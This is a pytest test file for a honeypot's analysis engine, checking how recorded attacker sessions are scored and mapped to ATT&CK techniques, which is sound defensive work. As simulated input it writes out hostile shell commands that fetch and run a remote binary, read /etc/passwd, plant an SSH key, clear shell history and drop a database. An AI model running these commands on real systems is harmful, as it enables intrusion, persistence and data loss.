import json

import pytest

from honeypot.analysis import weights as w
from honeypot.analysis.investigations import Investigation, Settings, investigate
from honeypot.telemetry.events import EventType
from tests.activity import ATTACKER, OTHER, SENSOR, Recorded, events_of

SHA = "b" * 64


def _one(*sessions: Recorded, settings: Settings | None = None) -> Investigation:
    (found,) = investigate(events_of(*sessions), settings)
    return found


def _points(item: Investigation) -> dict[str, int]:
    return {factor.name: factor.points for factor in item.score.factors}


def test_no_events_give_no_investigations() -> None:
    assert investigate([]) == []


def test_a_connection_alone_scores_nothing() -> None:
    item = _one(Recorded())
    assert (item.score.value, item.score.priority, item.score.factors) == (0, "low", ())
    assert item.id == item.sessions[0].session_id


# Logins


def test_different_passwords_are_guessing() -> None:
    session = Recorded()
    for number in range(5):
        session.login("root", f"guess{number}")
    item = _one(session)
    assert _points(item) == {w.PASSWORD_GUESSING: 11}
    evidence = item.behaviours[w.PASSWORD_GUESSING]
    assert evidence.examples == ["5 logins with 1 user name and 5 passwords"]
    assert evidence.count == 5
    assert evidence.events == [str(event.event_id) for event in session.events[1:6]]
    assert item.techniques["T1110.001"].observed


def test_guessing_is_recognised_across_connections() -> None:
    sessions = [Recorded(after=n * 5.0).login("root", f"guess{n}") for n in range(25)]
    item = _one(*sessions)
    assert item.behaviours[w.PASSWORD_GUESSING].confidence == "high"


def test_few_passwords_for_many_users_are_spraying() -> None:
    session = Recorded()
    for name in ("anna", "ben", "carl", "dora", "emil", "fred"):
        session.login(name, "Winter1!")
    item = _one(session)
    assert w.PASSWORD_SPRAYING in item.behaviours
    assert "T1110.003" in item.techniques


def test_the_same_login_again_is_no_guessing() -> None:
    session = Recorded()
    for _ in range(6):
        session.login("root", "same")
    item = _one(session)
    assert _points(item) == {w.REPEATED_LOGINS: 2}
    assert not item.techniques["T1110"].observed


def test_logins_that_hide_the_password_are_suspected_guessing() -> None:
    session = Recorded("smb")
    for number in range(6):
        session.login("admin", None, method="ntlmv2", credential_hash=f"hash{number}")
    item = _one(session)
    assert item.behaviours[w.PASSWORD_GUESSING].confidence == "low"
    assert not item.techniques["T1110"].observed


def test_keys_and_signatures_are_no_guesses() -> None:
    session = Recorded()
    for number in range(6):
        session.login("root", None, method="publickey", key_fingerprint=f"SHA256:{number}")
        session.login("AKIAEXAMPLE", None, method="aws-sigv4")
    assert _one(session).behaviours == {}


def test_the_number_of_attempts_can_be_configured() -> None:
    session = Recorded().login("root", "a").login("root", "b")
    assert _one(session).behaviours == {}
    assert w.PASSWORD_GUESSING in _one(session, settings=Settings(min_attempts=2)).behaviours


def test_an_accepted_login_is_a_suspected_valid_account() -> None:
    item = _one(Recorded().login("root", "root", accepted=True))
    assert not item.techniques["T1078"].observed
    assert item.score.value == 0


def test_a_login_that_worked_elsewhere_is_suspected_movement() -> None:
    first = Recorded().login("root", "s3cret", accepted=True)
    second = Recorded("redis", after=30).login("root", "s3cret")
    item = _one(first, second)
    evidence = item.behaviours[w.LATERAL_MOVEMENT]
    assert evidence.confidence == "low"
    assert evidence.examples == ["the login 'root' that ssh accepted was tried at redis"]
    assert not item.techniques["T1021"].observed


# Commands and findings


def test_a_command_sequence_is_reported_in_its_order() -> None:
    session = (
        Recorded()
        .command("uname -a", "recon")
        .command("wget http://45.0.0.1/x", "download")
        .command("sh x", "execution")
    )
    evidence = _one(session).behaviours[w.COMMAND_SEQUENCE]
    assert evidence.confidence == "high"
    assert evidence.examples == ["recon → download → execution"]


def test_text_typed_at_a_prompt_is_not_read_as_a_command() -> None:
    session = Recorded().command("wget", prompt="New password:")
    assert "T1105" not in _one(session).techniques


def test_commands_of_other_protocols_are_not_shell_commands() -> None:
    assert _one(Recorded("ftp").command("ID")).techniques == {}


def test_the_confidence_of_a_finding_lowers_its_points() -> None:
    sure = _one(Recorded("http").attack("sqli-union-select", "sql_injection"))
    unsure = _one(
        Recorded("http").attack("sqli-comment-terminator", "sql_injection", confidence="low")
    )
    assert _points(sure) == {w.EXPLOITATION: 35}
    assert _points(unsure) == {w.EXPLOITATION: 14}


def test_a_behaviour_counts_once() -> None:
    session = Recorded("http")
    for _ in range(50):
        session.attack("sqli-union-select", "sql_injection")
    item = _one(session)
    assert _points(item) == {w.EXPLOITATION: 35}
    assert item.behaviours[w.EXPLOITATION].count == 50
    assert len(item.behaviours[w.EXPLOITATION].events) == 5


def test_writing_where_access_is_kept_is_persistence() -> None:
    item = _one(Recorded("redis").attack("redis-config-dir", "file_write", "dir = /root/.ssh"))
    assert {"T1190", "T1098.004"} <= set(item.techniques)
    assert w.PERSISTENCE in item.behaviours


def test_the_same_attack_in_several_sessions_is_a_pattern() -> None:
    sessions = [
        Recorded("http", after=n * 10.0).attack("jndi-lookup", "jndi_injection") for n in range(3)
    ]
    evidence = _one(*sessions).behaviours[w.REPEATED_ATTACK]
    assert evidence.examples == ["jndi-lookup in 3 sessions"]


def test_connecting_to_several_services_is_discovery() -> None:
    sessions = [Recorded(name, after=i) for i, name in enumerate(("ssh", "http", "redis"))]
    item = _one(*sessions)
    assert item.behaviours[w.SERVICE_DISCOVERY].examples == [
        f"{ATTACKER} connected to 3 services: ssh, http, redis"
    ]
    assert w.SEVERAL_SERVICES not in _points(item)


def test_destroying_data_is_an_impact() -> None:
    session = Recorded("mysql").add(
        EventType.DATABASE_QUERY,
        {"statement": "DROP DATABASE shop", "operation": "DROP DATABASE"},
        ["database:destruction"],
    )
    assert "T1485" in _one(session).techniques


def test_mail_with_attachments_is_suspected_phishing() -> None:
    session = Recorded("smtp").add(
        EventType.EMAIL_RECEIVED,
        {
            "mail_from": "a@mail.example",
            "size": 100,
            "sha256": SHA,
            "attachments": [{"content_type": "application/zip", "size": 90, "sha256": SHA}],
            "urls": ["http://45.0.0.1/login"],
        },
    )
    item = _one(session)
    assert not item.techniques["T1566.001"].observed
    assert ("url", "http://45.0.0.1/login") in item.indicators
    assert item.files == {SHA: "unknown"}


# Files


def test_the_verdict_on_a_file_decides_its_weight() -> None:
    plain = _one(Recorded().upload(SHA))
    bad = _one(Recorded().upload(SHA).sample(SHA, "malicious", ("domain", "c2.attacker.net")))
    assert _points(plain) == {w.MALWARE_DELIVERY: 16}
    assert _points(bad) == {w.MALWARE_DELIVERY: 40}
    assert bad.files == {SHA: "malicious"}
    assert ("domain", "c2.attacker.net") in bad.indicators


def test_addresses_of_the_sensor_are_no_indicators() -> None:
    item = _one(Recorded().command(f"wget http://45.0.0.1/x; ping {SENSOR}"))
    assert item.indicators == (("url", "http://45.0.0.1/x"), ("ip", "45.0.0.1"))


# Canary tokens


def test_a_stolen_key_connects_two_decoys() -> None:
    visit = Recorded("cloud-metadata").attack("metadata-credentials", "credential_access")
    use = Recorded("s3", source=OTHER, after=60).login("ASIAEXAMPLE", None, method="aws-sigv4")
    use.canary("metadata-aws-key", issued_by="cloud-metadata", issued_to=ATTACKER)
    item = _one(visit, use)
    assert item.sources == (ATTACKER, OTHER)
    assert item.confidence == "high"
    assert {w.CANARY_USE, w.LATERAL_MOVEMENT, w.CREDENTIAL_ACCESS} <= set(item.behaviours)
    assert item.techniques["T1078"].observed
    assert item.techniques["T1078"].confidence == "high"


def test_a_token_that_is_no_credential_is_no_account() -> None:
    session = Recorded("http").canary("leaked-page", kind="url", field="target")
    item = _one(session)
    assert item.techniques == {}
    assert _points(item) == {w.CANARY_USE: 40}


# Scores and records


def _full_attack() -> list[Recorded]:
    session = Recorded()
    for number in range(5):
        session.login("root", f"guess{number}")
    session.login("root", "root", accepted=True)
    session.command("uname -a; cat /etc/passwd", "recon")
    session.command("wget http://45.0.0.1/x; chmod +x x; ./x", "download", "execution")
    session.command("echo k >> /root/.ssh/authorized_keys", "persistence")
    session.command("history -c", "evasion")
    web = Recorded("http", after=5).attack("jndi-lookup", "jndi_injection")
    return [session, web]


def test_a_score_is_the_sum_of_its_factors_up_to_a_hundred() -> None:
    item = _one(*_full_attack())
    points = _points(item)
    assert {w.SEVERAL_SERVICES, w.SEVERAL_TACTICS} <= set(points)
    assert sum(points.values()) > 100
    assert item.score.value == 100
    assert item.score.priority == "critical"
    for factor in item.score.factors:
        assert factor.explanation
        assert 0 < factor.points <= factor.weight


@pytest.mark.parametrize(
    ("weight", "priority"),
    [(24, "low"), (25, "medium"), (49, "medium"), (50, "high"), (74, "high"), (75, "critical")],
)
def test_priorities(weight: int, priority: str) -> None:
    session = Recorded("http").attack("sqli-union-select", "sql_injection")
    item = _one(session, settings=Settings(weights={w.EXPLOITATION: weight}))
    assert (item.score.value, item.score.priority) == (weight, priority)


def test_a_weight_of_zero_removes_a_factor() -> None:
    session = Recorded("http").attack("sqli-union-select", "sql_injection")
    item = _one(session, settings=Settings(weights={w.EXPLOITATION: 0}))
    assert item.score.factors == ()
    assert w.EXPLOITATION in item.behaviours


def test_the_confidence_of_a_score_follows_most_of_its_points() -> None:
    session = Recorded("http").attack("a", "sql_injection", confidence="low")
    assert _one(session).score.confidence == "low"
    session.attack("container-privileged", "container_escape")
    assert _one(session).score.confidence == "high"


def test_investigations_are_ordered_by_score_and_then_by_time() -> None:
    quiet = Recorded(source="198.51.100.1", after=100)
    earlier = Recorded(source="198.51.100.2")
    attack = Recorded("http", source="198.51.100.3").attack("x", "sql_injection")
    found = investigate(events_of(quiet, earlier, attack))
    assert [item.id for item in found] == [attack.id, quiet.id, earlier.id]


def test_seen_itself_outweighs_suspected() -> None:
    session = Recorded("http")
    session.attack("mysql-user-defined-function", "code_execution", confidence="high")
    assert not _one(session).techniques["T1505.001"].observed
    session.attack("mysql-command-execution", "code_execution", confidence="medium")
    evidence = _one(session).techniques["T1190"]
    assert evidence.observed
    assert evidence.count == 2


def test_the_record_is_json_and_explains_itself() -> None:
    record = json.loads(json.dumps(_one(*_full_attack()).to_record()))
    assert record["score"]["value"] == 100
    known = {event["id"] for event in record["techniques"]}
    assert {"T1110.001", "T1105", "T1098.004", "T1190"} <= known
    for technique in record["techniques"]:
        assert technique["status"] in ("observed", "suspected")
        assert technique["events"]
        assert technique["url"].startswith("https://attack.mitre.org/techniques/T")
    assert record["links"][0]["reasons"]
    assert record["sources"] == [ATTACKER]


def test_evidence_of_endless_input_stays_small() -> None:
    session = Recorded()
    for number in range(3000):
        session.login(f"user{number}", "x" * 4096)
        session.command(f"wget http://45.0.0.1/{number}/" + "y" * 5000, "download")
    item = _one(session)
    # Two hundred URLs are the largest part.
    assert len(json.dumps(item.to_record())) < 500_000
    (activity,) = item.sessions
    assert sum(len(password or "") for _, password in activity.credentials) < 200_000
    assert item.behaviours[w.PASSWORD_SPRAYING].count == 3000
